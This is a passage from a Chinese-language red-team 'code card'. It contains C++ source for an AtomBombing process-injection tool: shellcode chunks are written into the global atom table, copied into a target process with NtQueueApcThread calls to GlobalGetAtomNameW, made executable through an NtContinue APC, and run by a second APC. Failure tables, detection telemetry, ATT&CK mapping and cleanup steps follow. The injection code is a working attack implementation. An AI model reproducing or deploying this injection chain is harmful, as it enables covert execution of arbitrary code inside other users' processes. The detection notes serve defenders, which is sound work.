    if (execTid == 0) throw CardError(1, "E_NOT_FOUND", "target has no second thread for protect/execute APC");
    st.hThreadCopy = openTargetThread(copyTid);
    st.hThreadExec = openTargetThread(execTid);
    // 1) 探针原子：GlobalAddAtomW(<ATOM_DATA>) → GlobalFindAtomW/回读校验 → GlobalDeleteAtom
    std::wstring probe = toWide(o.atomData);
    if (probe.empty() || probe.size() > kMaxAtomChars || probe.find(L'\0') != std::wstring::npos)
        throw CardError(1, "E_ARG", "atom_data invalid (1..255 wide chars, no NUL)");
    ATOM probeAtom = addAtomChecked(probe, "probe");
    if (!verifyAtomContent(probeAtom, probe))
        throw CardError(3, "E_VERIFY", "probe atom not found or content mismatch");
    emitLog(kLogInfo, "atom.probe.ok", 0, "probe atom written and GlobalFindAtomW verified");
    deleteAtomSafe(probeAtom, "probe");
    emitLog(kLogInfo, "atom.probe.deleted", 0, "probe atom deleted");
    // 2) 计算远端布局并分配 PAGE_READWRITE 缓冲（只拿 RW）
    RemoteLayout L = computeLayout(plan.raw.size());
    L.base = allocRemoteBuffer(st.hProc, L.total);
    st.remoteBase = L.base;
    st.remoteTotal = L.total;
    emitLog(kLogInfo, "remote.alloc", 0, "remote PAGE_READWRITE buffer allocated", nullptr, (long long)L.total);
    // 3) 逐块写入 Atom 表：GlobalAddAtomW 每次 1–255 宽字符，写后立即 GlobalFindAtomW/回读校验
    std::vector<ATOM> chunkAtoms;
    for (size_t i = 0; i < plan.chunks.size(); ++i) {
        std::wstring w = unitsToWideString(plan.chunks[i].units);
        ATOM a = addAtomChecked(w, "payload chunk");
        if (!verifyAtomContent(a, w)) {
            deleteAtomSafe(a, "payload chunk");
            throw CardError(3, "E_VERIFY", "chunk atom verification failed");
        }
        chunkAtoms.push_back(a);
        st.atoms.push_back(a);  // 登记到清理器，异常路径可统一删除
        emitLog(kLogInfo, "atom.added", 0,
                "chunk=" + std::to_string(i) + " atom=" + hexAtom(a) + " chars=" + std::to_string(w.size()),
                nullptr, (long long)w.size() * 2);
    }
    // 4) 解析 ntdll 导出后执行第一轮 APC 拷贝，回读确认后删除块原子
    NtdllApi api = resolveNtdll();
    queueChunkCopyApcs(api, st.hThreadCopy, L, chunkAtoms, plan);
    if (!verifyRemotePayload(st.hVerify, L, plan.raw))
        throw CardError(2, "E_TIMEOUT", "APC copy not confirmed within window");
    deleteChunkAtoms(chunkAtoms);
    st.atoms.clear();  // 已删除的原子从清理器移除，避免析构重复 GlobalDeleteAtom
    // 5) 改保护：APC NtContinue 远程上下文调用 NtProtectVirtualMemory；线程 A 随后退出
    makeRemoteExecutable(api, st.hProc, st.hVerify, st.hThreadCopy, L);
    // 6) 第二轮 APC：把 remoteBuf 当例程排到线程 B 执行
    queueExecuteApc(api, st.hThreadExec, L);
    st.remoteLaunched = true;  // 远端页交给目标线程使用，清理器不再释放
    emitLog(kLogInfo, "done", 0, "atom chain completed: atoms deleted, payload APC queued",
            nullptr, (long long)plan.raw.size());
    return 0;
}

}  // namespace
```

条件：见卡头前提；`--selftest` 与 `--enumerate` 不打开目标进程、不写 Atom 表、不排 APC（`--enumerate` 只读会话 Atom 表区间）；正式路径要求目标至少两个线程、目标线程可进入可告警等待、只读句柄或 `--no-verify` 至少满足其一；任意阶段失败按 `CardError` 退出 1–4，正常完成退出 0。
检测/噪声：`--selftest` 无系统副作用；`--enumerate` 产生区间 `GlobalGetAtomNameW` 查询但无写入；正式路径依次出现 `GlobalAddAtomW`（探针与块原子）、`VirtualAllocEx(PAGE_READWRITE)`、多条例程为 `GlobalGetAtomNameW` 的 `NtQueueApcThread`、`ReadProcessMemory` 回读、`GlobalDeleteAtom`、`WriteProcessMemory` + 例程为 `NtContinue` 的 `NtQueueApcThread`、例程为匿名私有地址的 `NtQueueApcThread`，对应后文检测观测列出的多个遥测面。

### 15. main 入口与异常兜底

本段实现全局 `main`：调用 `run`，分层捕获 `CardError`、`std::exception` 与未知异常，统一写 `fatal` 日志并返回 D02 退出码 0–4；最后关闭日志文件句柄。`CardError` 的 `shortCode: detail` 原样写 `err`，标准异常与未知异常归 `E_INTERNAL`（2），不输出未知异常内容。

```cpp
// Atom表注入.cpp 第 15/15 段：main 入口与异常兜底
// main：进程入口；调用 run 并按 CardError → std::exception → ... 分层兜底，返回 D02 退出码 0–4。
// 失败分支：run 抛出的受控错误透传 code 与短码；其他异常统一按 E_INTERNAL(2) 记录，不泄漏内部状态。
int main(int argc, char** argv) {
    int rc = 0;
    try {
        // 正常流程：参数、配置、校验、Atom/APC 链路全部在 run 内完成
        rc = run(argc, argv);
    } catch (const CardError& e) {
        // 受控错误：err 写成 "<短码>: <说明>"，退出码取 CardError.code
        std::string er = std::string(e.shortCode) + ": " + e.detail;
        emitLog(kLogError, "fatal", e.code, "aborted", er.c_str());
        rc = e.code;
    } catch (const std::exception& e) {
        // 未预期的 C++ 标准异常按 E_INTERNAL(2) 兜底，CleanupState 已在栈展开时释放资源
        emitLog(kLogError, "fatal", 2, "aborted: unexpected exception", e.what());
        rc = 2;
    } catch (...) {
        // 未知异常不输出内容，同样按 E_INTERNAL(2) 退出
        emitLog(kLogError, "fatal", 2, "aborted: unknown exception");
        rc = 2;
    }
    closeLog();  // 退出前关闭日志文件，--help 路径下 g_logFile 为空为空操作
    return rc;
}
```

条件：见卡头前提；`main` 不直接操作任何目标资源，只负责日志收口与退出码映射；`--help` 与两个只读模式同样经此路径返回 0。
检测/噪声：正常路径只写 `done` 日志并关闭文件；失败路径写 `fatal` 并带 `err` 字段；不打印载荷字节、原子内容、远端地址与句柄值。

## 预期行为与失败分支

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不加载配置、不打开日志、不触碰目标与 Atom 表 | 0 | `E_OK` |
| `--selftest` | 按四层配置读取并校验 `<SHELLCODE_FILE>`，`stdout` 输出 `selftest ok: bytes=... chunks=... chunk_chars=... atom_data_chars=... no_write=1`；不打开目标进程、不写 Atom 表、不排 APC | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| `--enumerate` | 通过未文档化 `GlobalGetAtomTable` 枚举 `0xC000–0xFFFF` 并用 `GlobalGetAtomNameW` 过滤字符串原子，`stdout` 输出数量、ATOM 值与字符数（最多 64 条）；导出缺失记 `WARN` 输出 0 项 | 0 | `E_OK`（`atom.enumerate.begin`/`atom.enumerate.ok` 或 `atom.enumerate.unsupported`） |
| 正常完整链路 | 探针原子写入并校验 → 分配远端 `PAGE_READWRITE` → 逐块写 Atom 并校验 → 第一轮 APC `GlobalGetAtomNameW` 拷贝并回读确认 → 删除块原子 → APC `NtContinue` 调 `NtProtectVirtualMemory` 改 `RX`（改保护线程退出）→ 第二轮 APC 执行 `remoteBuf` | 0 | `E_OK`（`atom.probe.ok`/`atom.added`/`apc.copy.queued`/`apc.copy.verified`/`atom.deleted`/`remote.protect.done`/`apc.execute.queued`/`done`） |
| 载荷为空、超 16 MiB 或含 `0x0000` 宽字符单元 | 在写任何 Atom 之前拒绝，并指出首个零宽字符的单元字节偏移；`--selftest` 同样报错 | 3 | `E_VERIFY`（`fatal`） |
| `GlobalAddAtomW` 返回 0（表项耗尽/参数非法） | 记录 `GetLastError` 与 `atom.add.fail`，删除已写入原子并释放远端页后退出 | 2 | `E_INTERNAL`（`atom.add.fail`/`fatal`） |
| 探针或块原子 `GlobalFindAtomW`/回读内容不符 | 删除该原子后立即退出，不进入 APC 阶段 | 3 | `E_VERIFY`（`fatal`） |
| 目标进程不存在、无任何线程或只有 1 个线程（改保护/执行需 2 个） | 在写入探针原子之前退出 | 1 | `E_NOT_FOUND`（`fatal`） |
| `OpenProcess(VM_OPERATION\|VM_WRITE)`、`OpenThread(THREAD_SET_CONTEXT)`、`VirtualAllocEx`、`WriteProcessMemory` 被拒 | 按权限不足退出；已创建的原子与远端页由 `CleanupState` 回收 | 4 | `E_PERM`（`fatal` 或 `apc.fail`） |
| 目标线程未在 3 秒窗口进入可告警等待，远端载荷未被回读到一致字节 | 删除块原子、释放远端页（未执行）后退出 | 2 | `E_TIMEOUT`（`apc.copy.timeout`/`fatal`） |
| 改保护 APC 未被消费（线程未退出）或改保护后页仍无可执行位 | 线程未退出按超时退出；页仍 RW 按校验失败退出；远端页由清理器释放（该线程行为视目标状态而定，需恢复靶场） | 2 或 3 | `E_TIMEOUT` / `E_VERIFY`（`remote.protect.timeout`/`remote.protect.failed`） |
| `NtQueueApcThread` 返回 `STATUS_ACCESS_DENIED`（`0xC0000022`）或其他失败状态 | 分别按权限不足或内部错误退出，`err` 含十六进制 `NTSTATUS`；清理器回收原子与远端页 | 4 或 2 | `E_PERM` / `E_INTERNAL`（`apc.fail`） |
| `ntdll` 导出缺失或 `kernel32!GlobalGetAtomNameW` 不可解析 | 解析阶段即退出，不排队任何 APC | 3 | `E_VERIFY`（`fatal`） |
| 只读验证句柄被拒或指定 `--no-verify` | 记 `WARN` 继续，跳过往返确认与页保护确认，不改变退出码 | 0（若后续正常） | `E_OK`（`verify.unavailable`/`apc.copy.unverified`/`remote.protect.unverified`） |
| 显式 `--config`/`CSKF_CONFIG` 不存在或读取被拒 | 不进入合并，直接退出（读取被拒退出 4） | 1 或 4 | `E_ARG` / `E_PERM` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容 | 文件层拒绝 | 3 | `E_JSON` |
| 已知字段类型不符；未知参数或缺值；数值越界/非十进制；`<LOG_LEVEL>` 非枚举；`<ATOM_DATA>` 长度非法；路径超 260 字符或日志文件打不开 | 参数/配置校验失败（日志打不开为 4） | 1 或 3 或 4 | `E_ARG` / `E_VERIFY` / `E_PERM` |

## 对应检测观测

以下观测点按库内 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)（APC 注入与远程写入行）、[进程注入家族机制与源码拆解](../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md)、[T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)（T1055.004 异步过程调用节）与 [Shellcode 检测观测](../../../二进制/漏洞利用与开发/Shellcode命令卡/检测观测.md) 整理；本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，事件号与字段名以目标 Windows 版本 manifest 为准，规则名与阈值**写卡时回填**。

- **Atom 表写入与枚举**：`GlobalAddAtomW` 向会话全局 Atom 表写入 `0xC000–0xFFFF` 区间的字符串原子，探针原子随后 `GlobalDeleteAtom`、载荷块原子在拷贝确认后逐个 `GlobalDeleteAtom`；`GlobalGetAtomNameW`/`GlobalFindAtomW` 的批量查询与 `GlobalGetAtomTable` 区间枚举属非常规调用的附加特征。可观测面：内核 USER 对 Atom 表的操作在 ETW-TI `Microsoft-Windows-Threat-Intelligence` 的 USER 对象相关事件（视版本提供，字段与是否默认开启以目标 build 为准）、句柄/对象审计与 EDR 的 Atom 表行为审计；其它进程在测试窗口内可枚举到以 `0xC000` 起的长宽字符串原子且很快消失。误报来自正常程序使用 `GlobalAddAtomW` 注册私有消息/剪贴板格式（通常较短、生命周期长、不在测试窗口突发出现并删除），需结合时间窗与载荷块长度特征判定。对应规则名与阈值**写卡时回填**。
- **跨进程 APC 与例程地址**：第一轮每块一条 `NtQueueApcThread(hThread, GlobalGetAtomNameW, atom, remoteBuf+off, chunkChars+1)`，第二轮一条 `NtQueueApcThread(hThread, remoteBuf, 0, 0, 0)`，中间还有一条例程为 `ntdll!NtContinue`、第一参数指向远端数据区的 APC。可观测面：ETW-TI `NtQueueApcThread`（支持的 build 上带目标线程/进程、例程地址、三个参数与调用栈）、EDR 的 APC 遥测与例程地址归属判断；**APC 例程为 `GlobalGetAtomNameW`** 是高度可疑特征（正常程序不以此组合排队 APC），**例程落在无映像文件的可执行私有页**是执行阶段强信号，**例程为 `ntdll!NtContinue` 且参数指向非栈私有数据**是改保护跳板信号。Sysmon 8 只覆盖 `CreateRemoteThread`，不覆盖 `QueueUserAPC`/`NtQueueApcThread`，不能凭「Sysmon 无事件 8」判无行为；需以 ETW-TI 与内存扫描补足。误报来自合法的线程池/异步 I/O/调试器使用 APC，判定重点在例程地址、参数类型（ATOM 值小整数、远端匿名地址）与目标线程关联。对应规则名与阈值**写卡时回填**。
- **进程与线程访问掩码**：主句柄 `OpenProcess(PROCESS_VM_OPERATION|PROCESS_VM_WRITE)`（`GrantedAccess` 含 `0x8|0x20 = 0x28`）、`OpenThread(THREAD_SET_CONTEXT|SYNCHRONIZE)`（`0x0040|0x00100000`），验证句柄另出现 `PROCESS_VM_READ|PROCESS_QUERY_INFORMATION`（`0x0010|0x0400`）。可观测面：Sysmon 10（`ProcessAccess`：`SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`，需按目标版本核对字段名）与安全日志 4656/4663（若开启对象访问审计）、4688 记录本程序启动命令行；Sysmon 10 的 `CallTrace` 若包含 `kernel32!GlobalGetAtomNameW`/`ntdll!NtQueueApcThread` 调用帧可作为关联证据。仅 `0x28` 掩码本身不足以区分 AtomBombing 与普通远程写内存，需结合后续 APC 与 Atom 操作关联。对应规则名与阈值**写卡时回填**。
- **远端内存分配与保护翻转**：`VirtualAllocEx(..., PAGE_READWRITE)` 在目标进程产生新的 `MEM_PRIVATE`、`MEM_COMMIT` 可读写区，`WriteProcessMemory` 在其中写入 `CONTEXT`、参数槽与伪造栈，随后 `VirtualQueryEx`/扫描可见该区保护由 `RW(0x04)` 变为 `RX(0x20)`，最后凡可执行块承载 `remoteBuf` 执行。可观测面：ETW-TI `NtAllocateVirtualMemory`/`NtProtectVirtualMemory`（带 `BaseAddress`、`RegionSize`、`NewProtect`、`CallStack`，需 PPL/LightProtection 消费权限）、内存扫描快照（pe-sieve 类私有可执行页枚举、保护翻转时间线）与 EDR 的 `VirtualAllocEx`+`VirtualQueryEx` 组合行为；目标线程异常退出（改保护线程经 `RtlExitUserThread` 结束）在 `Microsoft-Windows-Kernel-Process` 线程结束事件与线程枚举变化中可见。误报来自 JIT、浏览器渲染与运行时动态代码生成（页为私有可执行但有映像/应用归属），需结合目标进程画像与非本线程退出关联。对应规则名与阈值**写卡时回填**。
- **目标侧内存残留与载荷特征**：Atom 内容本身是 UTF-16 宽字符形态（每 16 位单元为载荷的两个字节，可能含大量高位为零的 `0x00XX` 字节序列），在目标 RW/RX 私有区按小端写回后与原始 shellcode 字节完全一致；payload 执行前可被内存扫描按「私有可执行区 + 刚分配 + 无模块归属」命中，执行后若载荷未自清理则继续残留。检测方应记录进程创建/句柄打开/Atom 写入/APC 排队/分配/保护翻转/线程退出时间线，再对目标进程做内存快照与字符串/宽字符串特征扫描；误报条件与扫描策略按库内 YARA/Sigma/内存扫描规则集补充。对应规则名与阈值**写卡时回填**。
- **ATT&CK 回填**：`T1055`（Process Injection，<https://attack.mitre.org/techniques/T1055/>；AtomBombing 无独立子技术，归在进程注入基类下）与 `T1055.004`（Asynchronous Procedure Call，<https://attack.mitre.org/techniques/T1055.004/>；两轮 APC 排队与目标线程可告警执行）；另链 [T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 的 T1055.004 节与库内 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)；本卡专属检测规则映射条目与具体规则名**写卡时回填**。

## 清理与回滚

- 程序内正常清理：探针原子在 `GlobalFindAtomW` 校验后立即 `GlobalDeleteAtom`；载荷块原子在第一轮回读确认后由 `deleteChunkAtoms` 全部删除并清空清理器登记；主进程句柄、只读验证句柄、两个线程句柄在 `run` 返回时由 `CleanupState` 析构关闭。正常完成时远端缓冲保留给目标线程执行，不主动 `VirtualFreeEx`（避免释放正在执行的页），由可弃测试目标进程退出或被测试者结束该进程回收。
- 异常/中止清理：任何 `CardError`、标准异常或未知异常在栈展开时触发 `CleanupState::release`，删除尚未删除的原子、在 `remoteLaunched` 为假时用 `VirtualFreeEx(hProc, remoteBase, 0, MEM_RELEASE)` 释放远端页、关闭全部句柄；若改保护 APC 已让线程 A 退出或载荷已开始执行，程序无法回滚目标线程状态，应直接结束自建测试进程或恢复隔离虚拟机快照。
- 复验方法：运行后检查日志最后一条为 `done`、`fatal` 或预期告警事件；关闭程序后另起一次 `--enumerate` 确认 `0xC000–0xFFFF` 区间不再出现本卡探针原子与块原子（计数回到基线）；在目标进程中用 `VirtualQueryEx`/扫描器核对测试窗口内是否残留私有可执行页；若使用自建测试进程，直接终止该进程并确认无残留线程与页。
- 删除测试产物：删除编译产生的 `Atom表注入.exe`、`Atom表注入.obj`、临时 `cskf.json`、日志 `./cskf.jsonl`、自备测试载荷 `<SHELLCODE_FILE>` 副本与任何采集到的 `.etl`/`.evtx` 副本；核对仓库中只保留本卡 Markdown，无二进制、日志、配置或真实凭据残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_LOG_FILE`、`CSKF_TARGET_PID`、`CSKF_TARGET_TID`、`CSKF_SHELLCODE_FILE`、`CSKF_CHUNK_CHARS`、`CSKF_ATOM_DATA`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_LOG_FILE CSKF_TARGET_PID CSKF_TARGET_TID CSKF_SHELLCODE_FILE CSKF_CHUNK_CHARS CSKF_ATOM_DATA`）；若为采集临时启用 ETW 会话、Sysmon 配置或 Analytic 通道，用备份配置恢复并停掉自建会话；复验 `Get-ChildItem Env:CSKF_*` 为空且事件采集配置与测试前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md)（R-C2X-150 需求行与交付约定）、[控制通道与远程任务代码卡 README](README.md)（本次按限制只写卡文件，未改 README 与交接表）。
- [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[进程注入家族机制与源码拆解](../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md)、[T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)：APC 注入/远程写入行、T1055.004 异步过程调用节、Sysmon 10/4688 字段方向与 ATT&CK 子技术对照。
- [Shellcode 检测观测](../../../二进制/漏洞利用与开发/Shellcode命令卡/检测观测.md)：内存与执行遥测、内存扫描观测面与库内检测专题对应。

### 官方文档与上游出处（取得日期 2026-12-22）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| GlobalAddAtomW / GlobalFindAtomW / GlobalGetAtomNameW / GlobalDeleteAtom 函数 | Microsoft（Win32 API 文档） | <https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-globaladdatomw> ；<https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-globalfindatomw> ；<https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-globalgetatomnamew> ；<https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-globaldeleteatom> | 以官方站点当前版本为准；255 字符上限、NUL 终止与全局/本地 Atom 区分以该文档核对 | 文档 CC BY 4.0 |
| GlobalGetAtomTable（未文档化 kernel32 导出） | 社区逆向资料（非 Microsoft 正式文档） | 未给出公开官方页面；本卡按未文档化接口处理，签名与行为须按目标 Windows 版本实测核对 | 待核实 | 未文档化接口，仅作机制说明，未引用第三方代码 |
| NtQueueApcThread / NtContinue / NtProtectVirtualMemory / RtlExitUserThread | Microsoft（ntdll 导出，未在 Win32 文档中承诺稳定接口） | 以目标 Windows 版本 `ntdll.dll` 导出与符号为准 | 库内未归档源文档；本卡只按导出名运行时解析，未复制第三方实现 | 系统组件名称与导出归 Microsoft 所有，仅作出处标注 |
| Asynchronous Procedure Calls / Process Injection | Microsoft（Win32 文档）；The MITRE Corporation（ATT&CK T1055、T1055.004） | <https://learn.microsoft.com/en-us/windows/win32/sync/asynchronous-procedure-calls> ；<https://attack.mitre.org/techniques/T1055/> ；<https://attack.mitre.org/techniques/T1055.004/> | 页面版本以官方站点为准 | 文档 CC BY 4.0；ATT&CK 编号与名称 CC BY-SA 4.0（仅作出处标注） |
| AtomBombing 机制公开分析（Breen Machine 研究论文与后续 PoC 报道） | 公开安全研究（仅作机制出处，未复制代码） | 未在库内归档原文；本卡按公开机制描述自行编写示例与注释 | 取得日期 2026-12-22；版本待核实 | 原文许可待核实；本卡源码为独立实现 |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以卡内 `cl` 输出为准） | 官方文档与工具许可见对应页面 |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、事件编号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；未并入任何第三方 PoC 源码，不构成再授权。文中不包含真实 C2 地址、令牌、凭据、密钥、真实主机信息与真实恶意代码，示例时间戳、ATOM 值、日志与内存布局参数均为虚构或示意值。
取得日期：2026-12-22。
